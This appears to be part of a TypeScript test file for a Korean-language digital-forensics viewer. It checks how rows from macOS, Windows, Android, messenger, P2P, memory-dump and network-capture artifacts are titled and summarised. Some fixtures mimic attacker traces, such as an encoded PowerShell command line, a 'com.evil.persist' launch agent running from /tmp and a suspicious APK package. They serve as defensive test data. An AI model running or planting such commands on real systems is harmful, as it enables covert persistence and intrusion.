          mail_client_label_ko: "Windows 메일",
        },
        "C:/x/store.vol",
      ),
    ).toEqual({ title: "store.vol", detail: "Windows 메일 · decoded · 표 12건" });
    expect(
      titleOf(
        "email-client-parse-error",
        { reason_ko: "원본을 읽지 못해 건너뜀", error_type: "OSError" },
        prefs,
      ),
    ).toBe("원본을 읽지 못해 건너뜀");
    // 주소록은 직함(title)이 아니라 이름으로 — 한 abook.sqlite 에서 수백 건이 나온다.
    const abook = "C:/Users/a/AppData/Roaming/Thunderbird/Profiles/p1/abook.sqlite";
    expect(titleOf("contact", { display_name: "김민수", title: "부장", email: "m@x.kr" }, abook)).toBe(
      "김민수",
    );
    expect(titleOf("contact", { display_name: "이지현", title: "부장" }, abook)).toBe("이지현");
  });

  it("macOS 시스템: 하나의 QuarantineEventsV2·TCC.db 에서 나온 행들이 주소·권한으로 갈린다", () => {
    // macos.py L299-312 (격리) / L358-375 (TCC).
    const db = "/Users/a/Library/Preferences/com.apple.LaunchServices.QuarantineEventsV2";
    expect(
      titleOf("macos-quarantine-event", { data_url: "https://x.kr/a.dmg", agent_name: "Safari" }, db),
    ).toBe("https://x.kr/a.dmg");
    expect(
      titleOf("macos-quarantine-event", { origin_url: "https://y.kr/b.pkg", agent_name: "Chrome" }, db),
    ).toBe("https://y.kr/b.pkg");
    const tcc = "/Library/Application Support/com.apple.TCC/TCC.db";
    expect(
      summarizeArtifact(
        "macos-tcc-permission",
        {
          service: "kTCCServiceScreenCapture",
          client: "/Users/a/t/osascript",
          allowed: true,
          auth_reason: 3,
        },
        tcc,
      ),
    ).toEqual({ title: "kTCCServiceScreenCapture · osascript", detail: "허용 · 3 · /Users/a/t/osascript" });
    const access = (allowed: unknown) =>
      summarizeArtifact("macos-tcc-permission", { service: "kTCCServicePhotos", client: "a", allowed }, tcc)
        .detail;
    expect(["limited", "unknown", "", false].map(access)).toEqual([
      "제한적 허용 · a",
      "불명 · a",
      "불명 · a",
      "거부 · a",
    ]);
    expect(titleOf("macos-tcc-permission", { service: "kTCCServiceCamera", client: "/A/zoom.us" }, tcc)).toBe(
      "kTCCServiceCamera · zoom.us",
    );
    // macos.py L505-520: launchd plist — Label, not the file name.
    expect(
      titleOf(
        "macos-launch-agent",
        { label: "com.evil.persist", program: "/tmp/x" },
        "/L/LaunchAgents/a.plist",
      ),
    ).toBe("com.evil.persist");
    // L592-610: .fseventsd / snapshot hints repeat their folder name across parents.
    const hint = (relative: string) =>
      titleOf("macos-apfs-snapshot-hint", { source_relative_path: relative }, "/V/.snapshots");
    expect(hint("Volumes/A/.snapshots")).not.toBe(hint("Volumes/B/.snapshots"));
  });

  it("macOS 통합 로그: 한 .tracev3 의 행들이 메시지로, 메시지가 없으면 프로세스로 갈린다", () => {
    // unified_log.py L100-111 + unified_trace.py L296-299.
    const trace = "/private/var/db/diagnostics/Persist/0000.tracev3";
    expect(titleOf("macos-unified-log-event", { message: "mount failed", process: "kernel" }, trace)).toBe(
      "mount failed",
    );
    expect(
      titleOf(
        "macos-unified-log-event",
        { process: "sshd", subsystem: "com.apple.sshd", category: "auth", message_status: "missing-format" },
        trace,
      ),
    ).toBe("sshd · com.apple.sshd · auth");
    expect(
      titleOf("macos-unified-log-diagnostic", { reason: "unsupported-chunk", source_offset: 4096 }, trace),
    ).toBe("unsupported-chunk");
  });

  it("P2P: 한 AC_SearchStrings.dat 의 검색어와 한 resume.dat 의 전송이 각자 갈린다", () => {
    // p2p.py L710-733 (검색어) / L438-476 (전송) / L583-616 (공유 파일).
    const terms = "C:/Users/a/AppData/Local/eMule/config/AC_SearchStrings.dat";
    expect(
      titleOf("p2p-search-term", { term: "기밀 설계도", list_position: 0, client_label: "eMule" }, terms),
    ).toBe("기밀 설계도");
    expect(titleOf("p2p-search-term", { term: "movie 2026", list_position: 1 }, terms)).toBe("movie 2026");
    const resume = "C:/Users/a/AppData/Roaming/uTorrent/resume.dat";
    expect(titleOf("p2p-transfer", { name: "A.iso", state: "completed" }, resume)).toBe("A.iso");
    expect(titleOf("p2p-transfer", { name: "B.mkv", state: "incomplete" }, resume)).toBe("B.mkv");
    expect(
      summarizeArtifact(
        "p2p-shared-file",
        { file_name: "secret.zip", file_size: 2048, client_label: "eMule" },
        "C:/x/known.met",
      ),
    ).toEqual({ title: "secret.zip", detail: "eMule · 2.0 KB" });
  });

  it("원격 접속: 한 .reg 내보내기의 접속 대상들이 호스트로 갈린다", () => {
    // windows/remote_access.py L112-130 (레지스트리 내보내기) / L66-79 (.rdp).
    const reg = "C:/case/ntuser-terminal-server-client.reg";
    expect(titleOf("rdp-destination", { destination: "10.0.0.9" }, reg)).toBe("10.0.0.9");
    expect(titleOf("rdp-destination", { destination: "srv-dc01" }, reg)).toBe("srv-dc01");
    expect(
      summarizeArtifact(
        "rdp-config",
        { destination: "203.0.113.5:3389", username_hint: "admin", user: "a" },
        "C:/Users/a/Documents/Default.rdp",
      ),
    ).toEqual({ title: "203.0.113.5:3389", detail: "admin · a" });
    expect(
      titleOf(
        "third-party-remote-control-artifact",
        { product: "anydesk", artifact_role: "log" },
        "C:/Users/a/AppData/Roaming/AnyDesk/ad.trace",
      ),
    ).toBe("anydesk · ad.trace");
  });

  it("데스크톱 메신저: 한 SQLite 저장소의 메시지들이 본문으로 갈린다", () => {
    // windows/messenger.py L900-925 (메시지) / L972-979 (연락처) / L1820-1830 (앱 인벤토리).
    const store = "C:/Users/a/AppData/Roaming/Telegram Desktop/tdata/cache.db";
    expect(
      titleOf(
        "chat-message",
        { message_text_preview: "내일 9시에 보자", sender: "민수", service: "telegram" },
        store,
      ),
    ).toBe("내일 9시에 보자");
    expect(titleOf("chat-message", { message_text_preview: "파일 보냈어", sender: "지현" }, store)).toBe(
      "파일 보냈어",
    );
    expect(titleOf("chat-contact", { contact_name: "김민수", contact_id: "u7" }, store)).toBe("김민수");
    expect(
      summarizeArtifact(
        "chat-app-inventory",
        { app_label_ko: "텔레그램", user: "a", message_rows: 12 },
        "C:/x/tdata",
      ),
    ).toEqual({ title: "텔레그램 · a", detail: "메시지 12건" });
  });

  it("휴대폰과 연결: 한 기기 DB 의 메시지·통화·사진이 각자 갈린다", () => {
    // windows/phone_link.py L431-466 / L473-490 / L536-556 / L574-599.
    const db = "C:/Users/a/AppData/Local/Packages/Microsoft.YourPhone_8wekyb3d8bbwe/LocalCache/phone.db";
    expect(
      titleOf("phone-link-message", { message_text_preview: "지금 출발", counterpart: "010-1" }, db),
    ).toBe("지금 출발");
    expect(
      titleOf("phone-link-message", { message_text_preview: "도착했어", counterpart: "010-2" }, db),
    ).toBe("도착했어");
    expect(
      summarizeArtifact(
        "phone-link-call",
        { contact_name: "김민수", phone_number: "010-1", call_type: "수신", duration_seconds: 42 },
        db,
      ),
    ).toEqual({ title: "김민수", detail: "수신 · 42초 · 010-1" });
    expect(titleOf("phone-link-photo", { file_name: "IMG_0421.jpg" }, db)).toBe("IMG_0421.jpg");
    expect(titleOf("phone-link-device", { device_name: "Galaxy S24", device_id: "dev1" }, "C:/x/dev1")).toBe(
      "Galaxy S24",
    );
  });

  it("클라우드 동기화: 한 SyncEngineDatabase 의 파일·이벤트가 항목 경로로 갈린다", () => {
    // cloud_sync.py L941-977 (공통) / L1214-1232 (파일) / L1349-1370 (ODL 이벤트) / L1194-1202 (계정).
    const sync = "C:/Users/a/AppData/Local/Microsoft/OneDrive/settings/Personal/SyncEngineDatabase.db";
    expect(
      titleOf("cloud-sync-file", { item_path: "C:/OneDrive/기밀/a.xlsx", client_label: "OneDrive" }, sync),
    ).toBe("C:/OneDrive/기밀/a.xlsx");
    expect(titleOf("cloud-sync-file", { item_path: "C:/OneDrive/b.pdf" }, sync)).toBe("C:/OneDrive/b.pdf");
    expect(
      summarizeArtifact(
        "cloud-sync-event",
        {
          item_path: "C:/OneDrive/b.pdf",
          operation_label: "업로드",
          client_label: "OneDrive",
          actor: "a@x.kr",
        },
        "C:/x/General-2026.odl",
      ),
    ).toEqual({ title: "C:/OneDrive/b.pdf", detail: "OneDrive · 업로드 · a@x.kr" });
    expect(titleOf("cloud-sync-account", { actor: "a@x.kr", sync_root: "C:/OneDrive" }, sync)).toBe("a@x.kr");
  });

  it("Android: 항목 열이 APK 파일 이름이 아니라 패키지 이름이다", () => {
    // android.py L155-170 (APK) / L455-470 (앱 데이터) / parse_manifest L312.
    expect(
      summarizeArtifact(
        "android-apk",
        { package: "kr.co.evil.app", entry_name: "base.apk", manifest_format: "xml", risk_flags: ["a", "b"] },
        "/case/apk/base.apk",
      ),
    ).toEqual({ title: "kr.co.evil.app", detail: "base.apk · xml · 위험 표시 2건" });
    // 같은 base.apk 이름이어도 패키지가 다르면 행이 갈린다.
    expect(
      titleOf("android-apk", { package: "kr.co.other", entry_name: "base.apk" }, "/case/b/base.apk"),
    ).toBe("kr.co.other");
    expect(
      titleOf(
        "android-app-data",
        { package: "com.kakao.talk", data_category: "messaging" },
        "/c/KakaoTalk.db",
      ),
    ).toBe("com.kakao.talk · KakaoTalk.db");
  });

  it("카카오톡(macOS): 컨테이너마다 KakaoTalk.db 로 같던 이름이 상대 경로로 갈린다", () => {
    // kakaotalk_macos.py L265-316.
    const row = (relative: string) =>
      titleOf("kakaotalk-macos-database", { source_relative_path: relative }, "/C/a/KakaoTalk.db");
    expect(row("Users/a/Library/Containers/com.kakao.KakaoTalkMac/Data/KakaoTalk.db")).not.toBe(
      row("Users/b/Library/Containers/com.kakao.KakaoTalkMac/Data/KakaoTalk.db"),
    );
    expect(
      summarizeArtifact(
        "kakaotalk-macos-database",
        {
          source_relative_path: "Users/a/.../KakaoTalk.db",
          database_role: "message-store",
          sqlite_access: { open_status: "opened-read-only" },
        },
        "/C/a/KakaoTalk.db",
      ).detail,
    ).toBe("message-store · opened-read-only");
  });

  it("메모리: 한 pslist.json 의 프로세스·명령줄·연결이 각자 갈린다", () => {
    // memory.py L165-190 (행) / L331-340 (플러그인별 유형) / normalize_row L345-375.
    const out = "/case/memory/pslist.json";
    expect(titleOf("memory-process", { process_name: "lsass.exe", pid: "640" }, out)).toBe(
      "lsass.exe · PID 640",
    );
    expect(titleOf("memory-process", { process_name: "cmd.exe", pid: "4120" }, out)).toBe(
      "cmd.exe · PID 4120",
    );
    expect(
      titleOf(
        "memory-cmdline",
        { command_line: "powershell -enc ZQBj", process_name: "powershell.exe" },
        "/case/memory/cmdline.json",
      ),
    ).toBe("powershell -enc ZQBj");
    expect(
      summarizeArtifact(
        "memory-network",
        {
          local_address: "10.0.0.5:49312",
          foreign_address: "203.0.113.9:443",
          state: "ESTABLISHED",
          process_name: "chrome.exe",
          pid: "900",
        },
        "/case/memory/netscan.json",
      ),
    ).toEqual({ title: "10.0.0.5:49312 → 203.0.113.9:443", detail: "ESTABLISHED · chrome.exe · PID 900" });
  });

  it("문서·메모·로컬 LLM: 한 plum.sqlite 의 메모와 한 대화 DB 의 메시지가 본문으로 갈린다", () => {
    // generic.py L1963-1995 (메모) / L1997-2033 (복구 후보) / L2562-2590 (AI 대화) / L1760-1795 (문서 잠금).
    const plum = "C:/Users/a/AppData/Local/Packages/Microsoft.MicrosoftStickyNotes/LocalState/plum.sqlite";
    expect(titleOf("sticky-note", { text_preview: "금고 비밀번호 메모", account_hint: "a@x.kr" }, plum)).toBe(
      "금고 비밀번호 메모",
    );
    expect(titleOf("sticky-note", { text_preview: "장보기 목록" }, plum)).toBe("장보기 목록");
    expect(
      summarizeArtifact(
        "sticky-note-recovery-candidate",
        { text_preview: "삭제된 메모", recovery_reason: "bounded-scan" },
        plum,
      ),
    ).toEqual({ title: "삭제된 메모", detail: "복구 후보 · bounded-scan" });
    expect(
      titleOf(
        "desktop-ai-conversation-candidate",
        { content_preview: "이 코드 고쳐줘", product_hint: "ChatGPT" },
        "C:/x/chat.db",
      ),
    ).toBe("이 코드 고쳐줘");
    expect(
      summarizeArtifact(
        "document-lock-owner",
        { locked_document_name_hint: "계약서.docx", lock_owner: "김민수", lock_owner_host: "PC-01" },
        "C:/share/~$계약서.docx",
      ),
    ).toEqual({ title: "계약서.docx", detail: "김민수 · PC-01" });
  });

  it("네트워크 캡처의 행은 파일 이름이 아니라 요청·질의·통신 상대가 제목이다", () => {
    const title = (type: string, details: Record<string, unknown>) =>
      summarizeArtifact(type, details, "C:/x/capture").title;
    expect(title("network-http-request", { method: "GET", url: "http://a.example/b" })).toBe(
      "GET · http://a.example/b",
    );
    expect(title("network-dns-query", { query_name: "a.example" })).toBe("a.example");
    expect(title("network-conversation", { display_name: "10.0.0.5:1 → 10.0.0.9:80 (TCP)" })).toBe(
      "10.0.0.5:1 → 10.0.0.9:80 (TCP)",
    );
    expect(title("network-capture-file", { packet_count: 3 })).toBe("capture");
  });

  it("새로 더한 KIND_COLUMNS 는 항목 열이 쓰는 키를 다시 열로 두지 않는다", () => {
    const titleKeys: Record<string, string[]> = {
      "email-clients": ["subject", "account", "store_name", "profile_name"],
      "macos-system": ["service", "label", "source_relative_path", "data_url", "origin_url"],
      p2p: ["name", "file_name", "term", "nick"],
      "network-capture": ["url", "query_name", "display_name"],
      "windows-remote-access": ["destination", "entry_name", "product"],
      "windows-phone-link": ["message_text_preview", "contact_name", "file_name", "device_name"],
      "memory-volatility": ["process_name", "pid", "command_line", "local_address", "foreign_address"],
      "kakaotalk-macos": ["source_relative_path"],
    };
    for (const [kind, keys] of Object.entries(titleKeys)) {
      const defs = KIND_COLUMNS[kind];
      expect(defs, kind).toBeDefined();
      expect(defs?.length, kind).toBeGreaterThanOrEqual(3);
      expect(defs?.length, kind).toBeLessThanOrEqual(5);
      for (const def of defs ?? []) {
        for (const key of def.keys) expect(keys, `${kind} / ${def.header}`).not.toContain(key);
      }
      // The kind columns reach the grid layout (항목 · 선별 · 열들 · 시각 · 유형).
      const headers = artifactColumnsForKind(kind).map((c) => c.header);
      for (const def of defs ?? []) expect(headers, kind).toContain(def.header);
    }
  });
});
